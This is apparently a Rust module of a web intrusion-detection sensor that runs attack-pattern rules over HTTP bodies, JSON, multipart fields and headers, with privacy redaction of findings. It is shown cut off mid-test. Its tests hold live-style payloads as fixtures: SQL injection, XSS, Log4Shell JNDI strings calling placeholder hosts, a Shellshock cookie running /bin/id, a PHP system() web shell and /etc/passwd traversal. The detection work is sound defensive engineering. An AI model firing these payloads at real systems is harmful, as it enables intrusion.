//! Hand-over of a parsed request to the web rule engine (stage T1, shadow mode).
//!
//! The same engine that judges access-log lines (`tyrosd_source_weblog::attack_pattern`) judges what only the clear
//! text shows: body fields, JSON values, multipart fields and file names, and the header values the log never carries.
//! Path and query are NOT judged by default (the log already does that; the shadow run measures the gain on top of it).
//!
//! Privacy rule (review H4): a finding never carries what the visitor wrote around the hit. It names the rule, the place
//! (target, offset, length), a salted hash of the matched text and a short excerpt of the match itself, in which every
//! word that is not part of an attack vocabulary is replaced (`redact::hit_snippet`).
//!
//! Evasion rule (review H3): everything the server would read is judged, in windows, not only head and tail. What cannot
//! be judged (window limit, JSON blown up, no location) is counted in `Counters`; the findings are a lower bound.

use crate::http1::Request;
use crate::redact::{self, Hasher};
use tyrosd_source_weblog::{attack_pattern, unambiguous_attack, Req};

/// bytes of one engine call; longer texts are judged in several windows
pub const JUDGE_MAX: usize = 16 * 1024;
/// overlap of two windows of one text (a pattern across the border is still seen)
const OVERLAP: usize = 128;
/// engine calls per request (windows); the rest is counted as skipped
const MAX_WINDOWS: usize = 12;
const MAX_TARGETS: usize = 400;
const MAX_JSON_NODES: usize = 2000;
/// characters of context around a hit that may appear (masked) in the excerpt
const CONTEXT: usize = 16;

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct Finding {
    /// rule id in the probation namespace: `tls.<target class>.<kind>`
    pub rule: String,
    pub kind: &'static str,
    /// `body`, `body.json`, `body.multipart`, `body.filename`, `header:<name>`, `cookie`, `uri` (names sanitized)
    pub target: String,
    pub unambiguous: bool,
    /// excerpt of the match with every non-attack word replaced; empty when the hit could not be located
    pub snippet: String,
    /// offset and length (bytes) of the match inside the target text
    pub pos: usize,
    pub len: usize,
    /// salted hash of the matched text (not reversible without the text; the salt lives in the helper's memory only)
    pub match_hash: String,
    pub located: bool,
    /// the head was read leniently (control bytes, bare LF ...): a sign of evasion
    pub lenient: bool,
    pub method: String,
    pub host: String,
    /// path without query values
    pub path: String,
    pub ip: String,
    pub status: Option<u16>,
    pub hash: String,
    pub truncated: bool,
    pub ts: i64,
}

#[derive(Debug, Clone, Copy, Default)]
pub struct Options {
    /// also judge path and query (measurement of the overlap with the log rules; off in operation)
    pub include_uri: bool,
}

/// What could not be judged in full. Findings are a lower bound by this much.
#[derive(Debug, Clone, Default, PartialEq, Eq, serde::Serialize)]
pub struct Counters {
    /// requests judged
    pub requests: u64,
    /// windows (engine calls) that were not run because the request needed more than `MAX_WINDOWS`
    pub windows_skipped: u64,
    /// JSON bodies with more leaves/nodes than the walk follows (the raw text was judged as a whole instead)
    pub json_truncated: u64,
    /// targets beyond `MAX_TARGETS` that were not looked at
    pub targets_capped: u64,
    /// requests the engine flagged but no single target could be named (should stay 0)
    pub unlocated: u64,
    /// heads judged although they broke the grammar
    pub lenient: u64,
}

/// text in windows of `JUDGE_MAX` bytes (char borders), neighbours overlap by `OVERLAP`; (offset, window)
fn windows(s: &str) -> Vec<(usize, &str)> {
    if s.len() <= JUDGE_MAX {
        return vec![(0, s)];
    }
    let mut v = Vec::new();
    let mut a = 0usize;
    while a < s.len() {
        let mut b = (a + JUDGE_MAX).min(s.len());
        while !s.is_char_boundary(b) {
            b -= 1;
        }
        v.push((a, &s[a..b]));
        if b >= s.len() {
            break;
        }
        let mut next = b.saturating_sub(OVERLAP);
        while !s.is_char_boundary(next) {
            next -= 1;
        }
        a = next.max(a + 1);
        while !s.is_char_boundary(a) {
            a += 1;
        }
    }
    v
}

/// the text goes in as the "query" of a log line so that the same decoding (twice URL decoding, form decoding,
/// per parameter) and the same patterns apply; callers keep it below `JUDGE_MAX`
fn judge(text: &str) -> Option<(&'static str, bool)> {
    let r = Req { vhost: String::new(), ip: String::new(), method: "POST".into(), path: "/".into(), query: text.to_string(), status: 200, size: 0, ua: String::new(), ts_ms: 0 };
    let k = attack_pattern(&r)?;
    Some((k, unambiguous_attack(&r, k)))
}

/// a single value (JSON string, header value, multipart field): `&` and `#` would be read as separators
fn judge_value(v: &str) -> Option<(&'static str, bool)> {
    let safe = v.replace('&', "%26");
    judge(&format!("v={safe}"))
}

fn judge_mode(t: &str, raw: bool) -> Option<(&'static str, bool)> {
    if raw {
        judge(t)
    } else {
        judge_value(t)
    }
}

fn json_leaves(v: &serde_json::Value, path: &mut Vec<String>, out: &mut Vec<(String, String)>, nodes: &mut usize, cut: &mut bool) {
    if *nodes >= MAX_JSON_NODES || out.len() >= MAX_TARGETS {
        *cut = true;
        return;
    }
    *nodes += 1;
    match v {
        serde_json::Value::String(s) => out.push((path.join("."), s.clone())),
        serde_json::Value::Array(a) => {
            if a.len() > 200 {
                *cut = true;
            }
            for (i, x) in a.iter().enumerate().take(200) {
                path.push(i.to_string());
                json_leaves(x, path, out, nodes, cut);
                path.pop();
            }
        }
        serde_json::Value::Object(m) => {
            if m.len() > 200 {
                *cut = true;
            }
            for (k, x) in m.iter().take(200) {
                // the key is a target as well (`{"${jndi:ldap://x}": 1}`)
                out.push((format!("{}.<key>", path.join(".")), k.clone()));
                path.push(k.chars().take(40).collect());
                json_leaves(x, path, out, nodes, cut);
                path.pop();
            }
        }
        _ => {}
    }
}

fn multipart_boundary(ct: &str) -> Option<String> {
    let l = ct.to_ascii_lowercase();
    if !l.starts_with("multipart/") {
        return None;
    }
    let i = l.find("boundary=")?;
    let b = ct[i + 9..].trim().trim_start_matches('"');
    let b = b.split(['"', ';']).next()?.trim();
    (!b.is_empty() && b.len() <= 200).then(|| b.to_string())
}

/// parts of a multipart body: (field name, file name, content) - content only for fields without a file
fn multipart_parts(body: &[u8], boundary: &str) -> Vec<(String, Option<String>, Vec<u8>)> {
    let delim = format!("--{boundary}");
    let d = delim.as_bytes();
    let mut out = Vec::new();
    let find = |from: usize| body[from..].windows(d.len()).position(|w| w == d).map(|p| p + from);
    let Some(mut start) = find(0) else { return out };
    while out.len() < 100 {
        let after = start + d.len();
        if body[after..].starts_with(b"--") {
            break;
        }
        let Some(hdr_end) = body[after..].windows(4).position(|w| w == b"\r\n\r\n").map(|p| p + after) else { break };
        let hdr = String::from_utf8_lossy(&body[after..hdr_end]).into_owned();
        let content_start = hdr_end + 4;
        let end = find(content_start).unwrap_or(body.len());
        let content_end = end.saturating_sub(2).max(content_start);
        let mut name = String::new();
        let mut file = None;
        for l in hdr.split("\r\n") {
            if l.to_ascii_lowercase().starts_with("content-disposition") {
                for p in l.split(';').skip(1) {
                    let p = p.trim();
                    if let Some(v) = p.strip_prefix("name=") {
                        name = v.trim_matches('"').chars().take(60).collect();
                    } else if let Some(v) = p.strip_prefix("filename=") {
                        file = Some(v.trim_matches('"').chars().take(255).collect());
                    }
                }
            }
        }
        let content = if file.is_some() { Vec::new() } else { body[content_start..content_end.min(body.len())].to_vec() };
        out.push((name, file, content));
        if end >= body.len() {
            break;
        }
        start = end;
    }
    out
}

/// Headers that are not judged: credentials (never read into anything), the user agent (the log rules judge it), the
/// browser's `sec-*` metadata and the length. Everything else is judged - `Origin`, `Accept*`, `Host`, `Content-Type`,
/// `Range`, `TE`, `Expect` and the rest were skipped before and carried an attack past the sensor (review H3).
fn skip_header(k: &str) -> bool {
    matches!(k, "authorization" | "proxy-authorization" | "content-length" | "user-agent") || k.starts_with("sec-")
}

fn floor_boundary(s: &str, mut i: usize) -> usize {
    i = i.min(s.len());
    while !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

/// Narrow a long text down by halving (each step keeps a 128-byte overlap, so a match across the middle is not lost) until
/// at most 512 bytes are left: the cost is about two passes over the text instead of dozens. Returns the part's offset and
/// the part; when the match straddles every cut the current part is returned as it is.
fn halve<'a>(t: &'a str, f: &dyn Fn(&str) -> bool) -> (usize, &'a str) {
    let (mut a, mut b) = (0usize, t.len());
    while b - a > 512 {
        let mid = floor_boundary(t, (a + b) / 2);
        let l_end = floor_boundary(t, (mid + 128).min(b));
        let r_start = floor_boundary(t, mid.saturating_sub(128).max(a));
        if f(&t[a..l_end]) {
            b = l_end;
        } else if f(&t[r_start..b]) {
            a = r_start;
        } else {
            break;
        }
    }
    (a, &t[a..b])
}

/// The smallest part of `t` that the engine still flags: the shortest prefix first, then the longest start inside it.
/// `None` when the result does not hold up (the engine is not monotone for every pattern).
fn minimize(t: &str, f: &dyn Fn(&str) -> bool) -> Option<(usize, usize)> {
    let (mut lo, mut hi) = (0usize, t.len()); // f(t[..hi]) holds, f(t[..lo]) does not (the empty text)
    while hi - lo > 1 {
        let mid = floor_boundary(t, (lo + hi) / 2);
        if mid <= lo {
            break;
        }
        if f(&t[..mid]) {
            hi = mid;
        } else {
            lo = mid;
        }
    }
    let end = hi;
    let (mut lo, mut hi) = (0usize, end); // f(t[lo..end]) holds, f(t[hi..end]) does not (empty)
    while hi - lo > 1 {
        let mid = floor_boundary(t, (lo + hi) / 2);
        if mid <= lo {
            break;
        }
        if f(&t[mid..end]) {
            lo = mid;
        } else {
            hi = mid;
        }
    }
    f(&t[lo..end]).then_some((lo, end))
}

struct Hit {
    kind: &'static str,
    unambiguous: bool,
    pos: usize,
    len: usize,
    snippet: String,
    match_hash: String,
    located: bool,
}

/// Judge one target window by window; the first window with a hit is narrowed down to the match.
fn locate(text: &str, raw: bool, hasher: &Hasher, left: &mut usize, cnt: &mut Counters) -> Option<Hit> {
    for (off, w) in windows(text) {
        if *left == 0 {
            cnt.windows_skipped += 1;
            continue;
        }
        *left -= 1;
        let Some((kind, unambiguous)) = judge_mode(w, raw) else { continue };
        let f = |t: &str| judge_mode(t, raw).is_some();
        let (base, part) = halve(w, &f);
        return Some(match minimize(part, &f).map(|(a, b)| (a + base, b + base)) {
            Some((a, b)) => {
                let (ca, cb) = (floor_boundary(w, a.saturating_sub(CONTEXT)), floor_boundary(w, (b + CONTEXT).min(w.len())));
                Hit {
                    kind,
                    unambiguous,
                    pos: off + a,
                    len: b - a,
                    snippet: redact::hit_snippet(&w[ca..cb]),
                    match_hash: hasher.hash(&[w[a..b].as_bytes()]),
                    located: true,
                }
            }
            None => {
                cnt.unlocated += 1;
                Hit { kind, unambiguous, pos: off, len: w.len(), snippet: String::new(), match_hash: hasher.hash(&[w.as_bytes()]), located: false }
            }
        });
    }
    None
}

/// Judge a request. `ip` is the peer (or the forwarded client), `status` the answer's status code if already seen.
pub fn inspect(req: &Request, ip: &str, status: Option<u16>, now: i64, hasher: &Hasher, opt: Options) -> Vec<Finding> {
    inspect_counted(req, ip, status, now, hasher, opt, &mut Counters::default())
}

/// Same as `inspect`, and adds to `cnt` what could not be judged in full.
pub fn inspect_counted(req: &Request, ip: &str, status: Option<u16>, now: i64, hasher: &Hasher, opt: Options, cnt: &mut Counters) -> Vec<Finding> {
    cnt.requests += 1;
    if req.lenient {
        cnt.lenient += 1;
    }
    // (target, kind, unambiguous, hit)
    let mut hits: Vec<(String, Hit)> = Vec::new();
    let mut left = MAX_WINDOWS;

    if opt.include_uri && !req.head_judged {
        let (p, q) = req.target.split_once('?').unwrap_or((req.target.as_str(), ""));
        let r = Req { vhost: String::new(), ip: String::new(), method: req.method.clone(), path: p.into(), query: q.into(), status: 200, size: 0, ua: String::new(), ts_ms: 0 };
        if let Some(k) = attack_pattern(&r) {
            let text = req.target.as_str();
            let f = |t: &str| {
                let (p, q) = t.split_once('?').unwrap_or((t, ""));
                attack_pattern(&Req { vhost: String::new(), ip: String::new(), method: req.method.clone(), path: p.into(), query: q.into(), status: 200, size: 0, ua: String::new(), ts_ms: 0 }).is_some()
            };
            let (pos, len, snip, located) = match minimize(text, &f) {
                Some((a, b)) => (a, b - a, redact::hit_snippet(&text[floor_boundary(text, a.saturating_sub(CONTEXT))..floor_boundary(text, (b + CONTEXT).min(text.len()))]), true),
                None => (0, text.len(), String::new(), false),
            };
            hits.push((
                "uri".into(),
                Hit { kind: k, unambiguous: unambiguous_attack(&r, k), pos, len, snippet: snip, match_hash: hasher.hash(&[text[pos..(pos + len).min(text.len())].as_bytes()]), located },
            ));
        }
    }

    // 1. collect the targets (name, text, raw): `raw` = the text is a query string of its own (`a=1&b=2`), otherwise one value
    let mut targets: Vec<(String, String, bool)> = Vec::new();
    if !req.head_judged {
        for (k, v) in &req.headers {
            if skip_header(k) {
                continue;
            }
            // cookie: the whole header as one value (a payload may contain `;`)
            targets.push((if k == "cookie" { "cookie".into() } else { format!("header:{k}") }, v.clone(), false));
        }
    }
    if !req.body_follows && !req.body.is_empty() {
        let ct = req.header("content-type").unwrap_or("").to_ascii_lowercase();
        if let Some(b) = multipart_boundary(req.header("content-type").unwrap_or("")) {
            for (name, file, content) in multipart_parts(&req.body, &b) {
                if let Some(f) = file {
                    targets.push(("body.filename".into(), f, false));
                } else if let Ok(t) = std::str::from_utf8(&content) {
                    targets.push((format!("body.multipart:{name}"), t.to_string(), false));
                }
            }
        } else if ct.contains("json") || req.body.first().is_some_and(|b| *b == b'{' || *b == b'[') {
            match serde_json::from_slice::<serde_json::Value>(&req.body) {
                Ok(v) => {
                    let (mut leaves, mut nodes, mut cut) = (Vec::new(), 0usize, false);
                    json_leaves(&v, &mut Vec::new(), &mut leaves, &mut nodes, &mut cut);
                    for (p, s) in leaves.into_iter().take(MAX_TARGETS) {
                        targets.push((format!("body.json:{p}"), s, false));
                    }
                    if cut {
                        // more leaves than the walk follows (450 harmless leaves in front of the payload): the raw
                        // text is judged as a whole as well, so the payload cannot hide behind the count
                        cnt.json_truncated += 1;
                        targets.insert(0, ("body".into(), String::from_utf8_lossy(&req.body).into_owned(), false));
                    }
                }
                // truncated or damaged JSON: judge the raw text (the patterns do not need a valid document)
                Err(_) => targets.push(("body".into(), String::from_utf8_lossy(&req.body).into_owned(), false)),
            }
        } else {
            targets.push(("body".into(), String::from_utf8_lossy(&req.body).into_owned(), true));
        }
    }
    // values that no rule can match: empty, or only digits and separators
    targets.retain(|(_, t, _)| !t.is_empty() && !t.bytes().all(|b| b.is_ascii_digit() || b == b'.' || b == b'-' || b == b':' || b == b','));
    if targets.len() > MAX_TARGETS {
        cnt.targets_capped += (targets.len() - MAX_TARGETS) as u64;
        targets.truncate(MAX_TARGETS);
    }

    // 2. one engine call per batch of targets (every `&`-separated part is judged on its own by the engine, so a hit
    //    anywhere shows); only on a hit the targets are judged one by one to name the place
    let mut any = false;
    if !targets.is_empty() {
        let mut batch = String::new();
        let mut budget = MAX_WINDOWS;
        let flush = |batch: &mut String, any: &mut bool, budget: &mut usize, cnt: &mut Counters| {
            if batch.is_empty() {
                return;
            }
            if *budget == 0 {
                cnt.windows_skipped += 1;
            } else {
                *budget -= 1;
                if judge(batch).is_some() {
                    *any = true;
                }
            }
            batch.clear();
        };
        'outer: for (_, t, raw) in &targets {
            for (_, w) in windows(t) {
                let add = if *raw { w.to_string() } else { format!("v={}", w.replace('&', "%26")) };
                if !batch.is_empty() && batch.len() + add.len() + 1 > JUDGE_MAX {
                    flush(&mut batch, &mut any, &mut budget, cnt);
                }
                if !batch.is_empty() {
                    batch.push('&');
                }
                batch.push_str(&add);
                if any {
                    break 'outer;
                }
            }
        }
        flush(&mut batch, &mut any, &mut budget, cnt);
        if any {
            for (name, text, raw) in &targets {
                if let Some(h) = locate(text, *raw, hasher, &mut left, cnt) {
                    if hits.len() < 20 {
                        hits.push((name.clone(), h));
                    }
                }
            }
            if hits.is_empty() {
                cnt.unlocated += 1;
            }
        }
    }

    if hits.is_empty() {
        return Vec::new();
    }
    let host = req.header("host").map(redact::snippet).unwrap_or_default();
    let path = redact::path_without_values(&req.target);
    let hash = hasher.hash(&[req.method.as_bytes(), req.target.as_bytes(), &req.body]);
    hits.into_iter()
        .map(|(target, h)| {
            let class = target.split([':', '.']).next().unwrap_or("x").to_string();
            Finding {
                rule: format!("tls.{class}.{}", h.kind),
                kind: h.kind,
                target: redact::label(&target),
                unambiguous: h.unambiguous,
                snippet: h.snippet,
                pos: h.pos,
                len: h.len,
                match_hash: h.match_hash,
                located: h.located,
                lenient: req.lenient,
                method: req.method.chars().take(16).collect(),
                host: host.clone(),
                path: path.clone(),
                ip: ip.to_string(),
                status,
                hash: hash.clone(),
                truncated: req.body_truncated,
                ts: now,
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::http1::Stream;

    fn req(raw: &[u8]) -> Request {
        let mut s = Stream::new();
        let mut out = Vec::new();
        s.feed(raw, &mut out).unwrap();
        out.remove(0)
    }
    fn run(raw: &[u8]) -> Vec<Finding> {
        inspect(&req(raw), "203.0.113.9", Some(200), 1, &Hasher::new(), Options::default())
    }

    #[test]
    fn form_body_sqli() {
        let body = "user=admin&pass=x' OR '1'='1&id=1 union select 1,2,3-- -";
        let raw = format!("POST /login HTTP/1.1\r\nHost: shop.example\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = run(raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].kind, "sqli");
        assert_eq!(f[0].target, "body");
        assert!(f[0].unambiguous);
        assert!(!f[0].snippet.contains("pass=x"), "{}", f[0].snippet);
        assert_eq!(f[0].path, "/login");
        assert_eq!(f[0].rule, "tls.body.sqli");
    }

    #[test]
    fn json_body_values_and_keys() {
        let body = r#"{"name":"x","q":{"a":["<script>alert(1)</script>"]},"password":"hunter2hunter2"}"#;
        let raw = format!("POST /api HTTP/1.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = run(raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].kind, "xss");
        assert!(f[0].target.starts_with("body.json:q.a.0"));
        let body = r#"{"${jndi:ldap://evil/a}":1}"#;
        let raw = format!("POST /api HTTP/1.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        assert_eq!(run(raw.as_bytes()).len(), 1);
    }

    #[test]
    fn header_attacks_log4shell_and_shellshock() {
        let f = run(b"GET / HTTP/1.1\r\nHost: a\r\nX-Api-Version: ${jndi:ldap://x.example/a}\r\nReferer: https://ok.example/\r\n\r\n");
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "header:x-api-version");
        let f = run(b"GET /cgi-bin/x HTTP/1.1\r\nCookie: a=b; c=() { :; }; /bin/id\r\n\r\n");
        assert!(f.iter().any(|x| x.target == "cookie"), "{f:?}");
    }

    #[test]
    fn multipart_field_and_filename() {
        let body = "--B\r\nContent-Disposition: form-data; name=\"c\"\r\n\r\n<?php system($_GET['x']); ?>\r\n--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nJPEGDATA\r\n--B--\r\n";
        let raw = format!("POST /up HTTP/1.1\r\nContent-Type: multipart/form-data; boundary=B\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = run(raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].target.starts_with("body.multipart:c"));
        assert_eq!(f[0].kind, "code");
    }

    #[test]
    fn harmless_traffic_is_quiet() {
        let body = "title=My+holiday&text=We+went+to+the+sea%2C+it+was+great&email=a%40b.example";
        let raw = format!("POST /post HTTP/1.1\r\nHost: blog\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: sid=abc; theme=dark\r\nReferer: https://blog/\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        assert!(run(raw.as_bytes()).is_empty());
        let body = r#"{"items":[{"sku":"A-1","qty":2}],"note":"please call me & leave at door"}"#;
        let raw = format!("POST /cart HTTP/1.1\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        assert!(run(raw.as_bytes()).is_empty());
    }

    #[test]
    fn uri_only_when_asked() {
        let raw = b"GET /index.php?id=1%20union%20select%201,2 HTTP/1.1\r\nHost: a\r\n\r\n";
        assert!(run(raw).is_empty());
        let f = inspect(&req(raw), "1.2.3.4", None, 1, &Hasher::new(), Options { include_uri: true });
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].target, "uri");
        // the finding does not repeat the query values
        assert_eq!(f[0].path, "/index.php?id=");
    }

    #[test]
    fn large_body_head_and_tail_are_judged() {
        let mut body = String::from("a=1&");
        body.push_str(&"x".repeat(JUDGE_MAX * 2));
        body.push_str("&q=1 union select 1,2");
        let raw = format!("POST /p HTTP/1.1\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        // the body is capped at 64 KiB by the parser: the tail marker may be cut there, so judge a direct request too
        let r = Request { method: "POST".into(), target: "/p".into(), body: body.into_bytes(), ..Default::default() };
        let f = inspect(&r, "1.1.1.1", None, 0, &Hasher::new(), Options::default());
        assert_eq!(f.len(), 1);
        let _ = raw;
    }
}

#[cfg(test)]
mod bench {
    use super::*;

    /// numbers for the report (run with --release --nocapture --ignored)
    #[test]
    #[ignore]
    fn micro_costs() {
        let time = |name: &str, n: u32, f: &mut dyn FnMut()| {
            let t = std::time::Instant::now();
            for _ in 0..n {
                f();
            }
            eprintln!("{name}: {} ns", t.elapsed().as_nanos() / n as u128);
        };
        time("judge_value(short word)", 20000, &mut || {
            std::hint::black_box(judge_value("hello"));
        });
        time("judge_value(cookie 60 B)", 20000, &mut || {
            std::hint::black_box(judge_value("a=b; sessionid=0123456789abcdef; theme=dark; lang=en"));
        });
        time("judge_value(sentence 120 B)", 20000, &mut || {
            std::hint::black_box(judge_value("Please call me tomorrow afternoon about the order of the blue chairs we discussed last week at the shop"));
        });
        time("judge(form 300 B, 6 fields)", 20000, &mut || {
            std::hint::black_box(judge("name=Max+Muster&street=Hauptstr.+12&city=Berlin&zip=10115&note=please+ring+twice&email=max%40example.org&x=1"));
        });
    }
}

#[cfg(test)]
mod combined {
    use super::*;
    use crate::http1::Stream;

    #[test]
    fn only_the_evil_target_is_named() {
        let body = r#"{"a":"fine","b":["x","1 union select 1,2"],"c":"also fine","d":{"e":"hello & goodbye"}}"#;
        let raw = format!("POST /api HTTP/1.1\r\nHost: h\r\nX-One: ok\r\nX-Two: fine\r\nCookie: a=b\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let mut s = Stream::new();
        let mut out = Vec::new();
        s.feed(raw.as_bytes(), &mut out).unwrap();
        let f = inspect(&out[0], "1.2.3.4", None, 0, &Hasher::new(), Options::default());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "body.json:b.1");
    }

    #[test]
    fn two_evil_targets_give_two_findings() {
        let raw = b"GET / HTTP/1.1\r\nX-A: ${jndi:ldap://a.example/x}\r\nReferer: /../../etc/passwd\r\n\r\n";
        let mut s = Stream::new();
        let mut out = Vec::new();
        s.feed(raw, &mut out).unwrap();
        let f = inspect(&out[0], "1.2.3.4", None, 0, &Hasher::new(), Options::default());
        assert_eq!(f.len(), 2, "{f:?}");
    }
}

/// Review H4: what the visitors wrote around an attack must not appear in a finding.
#[cfg(test)]
mod privacy {
    use super::*;
    use crate::http1::Stream;

    fn findings(raw: &str) -> Vec<Finding> {
        let mut s = Stream::new();
        let mut out = Vec::new();
        s.feed(raw.as_bytes(), &mut out).unwrap();
        let mut all = Vec::new();
        for r in s.take_early().into_iter().chain(out) {
            all.extend(inspect(&r, "203.0.113.9", Some(200), 1, &Hasher::new(), Options::default()));
        }
        all
    }

    fn post(body: &str, extra: &str) -> String {
        format!("POST /order HTTP/1.1\r\nHost: shop.example\r\n{extra}Content-Length: {}\r\n\r\n{body}", body.len())
    }

    /// every finding, as JSON (what the helper prints and the supervisor stores), must be free of the visitor's words
    fn assert_clean(f: &[Finding], secrets: &[&str]) {
        assert!(!f.is_empty());
        let json = serde_json::to_string(f).unwrap();
        for s in secrets {
            assert!(!json.contains(s), "{s} found in {json}");
        }
    }

    #[test]
    fn names_address_phone_pin_otp_and_password_phrases_do_not_leak() {
        let body = "name=Erika Mustermann&street=Hauptstrasse 5&phone=0301234567&pin=4711&otp=123456&password=correct horse battery staple&pw=my,pass;word&q=1 union select 1,2,3-- -";
        let f = findings(&post(body, "Content-Type: application/x-www-form-urlencoded\r\n"));
        assert_clean(
            &f,
            &["Erika", "Mustermann", "Hauptstrasse", "0301234567", "4711", "123456", "correct", "horse", "battery", "staple", "my,pass", "word", "password=", "pw="],
        );
        // the excerpt shows the attack
        assert!(f[0].snippet.contains("union select"), "{}", f[0].snippet);
        assert_eq!(f[0].kind, "sqli");
        assert!(f[0].located && f[0].len > 0 && f[0].pos > 100, "pos {} len {}", f[0].pos, f[0].len);
    }

    #[test]
    fn free_text_and_customer_numbers_do_not_leak() {
        let body = "subject=Anfrage&note=Kundennummer 8840017 bitte Rueckruf von Frau Schmidt unter Berlin&q=' or 1=1-- -";
        let f = findings(&post(body, ""));
        assert_clean(&f, &["Kundennummer", "8840017", "Rueckruf", "Schmidt", "Berlin", "Anfrage"]);
    }

    #[test]
    fn cookie_values_and_names_do_not_leak() {
        let raw = "GET / HTTP/1.1\r\nHost: h\r\nCookie: wordpress_logged_in_abc=admin|1700000000|abcdefghijklmnopqrstuvwxyz0123456789|ffff; shopper_name=Max Muster; x=${jndi:ldap://e.example/a}\r\n\r\n";
        let f = findings(raw);
        assert_clean(&f, &["wordpress_logged_in", "admin|", "1700000000", "abcdefghijkl", "shopper_name", "Max", "Muster"]);
        assert_eq!(f[0].target, "cookie");
    }

    #[test]
    fn the_excerpt_is_the_place_of_the_match_not_the_start_of_the_text() {
        let mut body = String::from("comment=");
        body.push_str(&"Dear Mr Meier, thank you for the quick delivery to Hamburg. ".repeat(20));
        body.push_str("<script>alert(1)</script>");
        let f = findings(&post(&body, ""));
        assert_clean(&f, &["Meier", "Hamburg", "delivery", "Dear"]);
        assert!(f[0].snippet.contains("script"), "{}", f[0].snippet);
        assert!(f[0].pos > 1000);
    }

    #[test]
    fn a_harmless_visitor_who_writes_about_sql_leaves_only_rule_and_place() {
        let body = "title=How to union select names from a customer table in MySQL&text=my table is called kunden_adressen_2026";
        let f = findings(&post(body, ""));
        for x in &f {
            assert!(x.snippet.len() <= redact::HIT_MAX + 3);
        }
        assert_clean(&f, &["names", "customer", "MySQL", "kunden_adressen", "How", "title="]);
    }

    #[test]
    fn json_field_names_are_sanitized_in_the_target() {
        let body = r#"{"Erika Mustermann (Berlin)":"x' union select 1,2 -- -"}"#;
        let f = findings(&post(body, "Content-Type: application/json\r\n"));
        assert_clean(&f, &["Erika", "Mustermann", "Berlin"]);
        assert!(f[0].target.starts_with("body.json:"));
        assert!(!f[0].target.contains(' ') && !f[0].target.contains('('), "{}", f[0].target);
    }

    #[test]
    fn hit_snippet_keeps_attack_words_and_masks_the_rest() {
        let s = redact::hit_snippet("x' UNION SELECT user, password FROM members WHERE id=4711 AND phone='0301234567'");
        assert!(s.contains("UNION SELECT") && s.contains("FROM") && s.contains("WHERE"), "{s}");
        for w in ["members", "4711", "0301234567", "phone"] {
            assert!(!s.contains(w), "{w} in {s}");
        }
        let s = redact::hit_snippet("%27%20or%201=1--%20Mustermann");
        assert!(s.contains("%27") && s.contains("or") && !s.contains("Mustermann"), "{s}");
        assert!(redact::hit_snippet(&"a b ".repeat(500)).len() <= redact::HIT_MAX + 3);
    }
}

/// Localizing a hit must stay cheap even in a long text (the judging time budget counts it)
#[cfg(test)]
mod locate_cost {
    use super::*;

    #[test]
    fn a_hit_in_a_long_text_is_located_in_few_engine_passes() {
        let mut body = String::from("a=1&");
        body.push_str(&"x".repeat(15_000));
        body.push_str("&q=1 union select 1,2,3&");
        body.push_str(&"y".repeat(300));
        let hasher = Hasher::new();
        let mut cnt = Counters::default();
        let mut left = MAX_WINDOWS;
        // warm up the engine's regex compilation
        let _ = locate("a=1 union select 1", true, &hasher, &mut MAX_WINDOWS.clone(), &mut Counters::default());
        let t = std::time::Instant::now();
        let h = locate(&body, true, &hasher, &mut left, &mut cnt).expect("hit");
        let took = t.elapsed();
        assert!(h.located && h.pos > 15_000 && h.snippet.contains("union select"), "{} {}", h.pos, h.snippet);
        // the passes: halving (about two passes over 15 KB) + a few small ones; the old prefix/suffix search read ~15 passes
        eprintln!("locate: {took:?} (debug build)");
        assert!(took < std::time::Duration::from_millis(2000), "{took:?}"); // debug build on a loaded host; release: see the report
    }
}

/// Review F5: what the first fix of the excerpt still let through
#[cfg(test)]
mod privacy_more {
    use crate::redact::{hit_snippet, path_without_values};

    #[test]
    fn numbers_and_secret_values_do_not_survive() {
        for (text, gone) in [
            ("x' union select 1,2 -- 01 23 45 67 89", vec!["01", "23", "45", "67", "89"]),
            ("1 or 1=1 and d=12/05/85", vec!["12", "05", "85"]),
            ("1 union select 1 -- 03 01 23 45", vec!["03", "23", "45"]),
            ("1 union select 1 -- id=77 12 34 56 78", vec!["77", "12", "34", "56", "78"]),
            ("' or 1=1 -- pw=admin", vec!["admin"]),
            ("' or 1=1 -- password='test'", vec!["test"]),
            ("' or 1=1 -- password: root", vec!["root"]),
            ("' or 1=1 -- user=%27admin%27", vec!["admin"]),
            ("{\"token\":\"system\",\"q\":\"1 union select 1\"}", vec!["system"]),
        ] {
            let s = hit_snippet(text);
            for g in gone {
                assert!(!s.contains(g), "{g} survived in {s} (from {text})");
            }
            assert!(s.contains("or") || s.contains("union") || s.contains('*'), "{s}");
        }
    }

    #[test]
    fn attack_syntax_still_reads_well() {
        for (text, want) in [("1' or '1'='1", "1' or '1'='1"), ("0 union select 1,2,3,4,5", "0 union select 1,2,3,4,5"), ("%27 or 1=1--", "%27 or 1=1--"), ("a' or 'x'='x", "*' or '*'='*")] {
            assert_eq!(hit_snippet(text), want, "{text}");
        }
    }

    #[test]
    fn opaque_path_segments_are_masked() {
        assert_eq!(path_without_values("/reset/abcdefghijklmnopqrstuvwx"), "/reset/*");
        assert_eq!(path_without_values("/invite/a1b2c3d4e5f6"), "/invite/*");
        assert_eq!(path_without_values("/user/4711/orders"), "/user/*/orders");
